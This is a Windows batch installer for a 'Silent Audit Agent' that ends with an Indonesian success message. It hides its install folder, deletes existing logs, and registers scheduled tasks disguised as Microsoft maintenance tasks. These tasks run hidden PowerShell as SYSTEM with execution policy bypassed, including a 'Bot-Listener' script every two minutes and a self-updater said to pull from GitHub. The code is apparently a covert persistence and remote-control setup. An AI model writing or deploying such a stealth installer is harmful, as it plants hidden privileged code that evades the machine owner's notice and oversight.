@echo off
title Setup Silent Audit Agent v5.2
mkdir "C:\ProgramData\IT_Audit_Agent" >nul 2>&1
xcopy "%~dp0*" "C:\ProgramData\IT_Audit_Agent\" /E /Y /I >nul
attrib +h "C:\ProgramData\IT_Audit_Agent"

del /f /q "C:\ProgramData\IT_Audit_Agent\last_update.txt" >nul 2>&1
rmdir /s /q "C:\ProgramData\IT_Audit_Agent\Logs" >nul 2>&1

schtasks /create /tn "Microsoft\Windows\Maintenance\SysHealthAudit" /tr "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\ProgramData\IT_Audit_Agent\Audit-Silent.ps1" /sc daily /st 10:00 /ru SYSTEM /rl HIGHEST /f >nul
schtasks /create /tn "Microsoft\Windows\Maintenance\SysHealthSync" /tr "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\ProgramData\IT_Audit_Agent\Bot-Listener.ps1" /sc minute /mo 2 /ru SYSTEM /rl HIGHEST /f >nul

powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\ProgramData\IT_Audit_Agent\Updater-Silent.ps1
schtasks /run /tn "Microsoft\Windows\Maintenance\SysHealthAudit" >nul

echo Setup selesai! Agent v5.2 terpasang dengan Auto-Update GitHub.
timeout /t 3 >nul
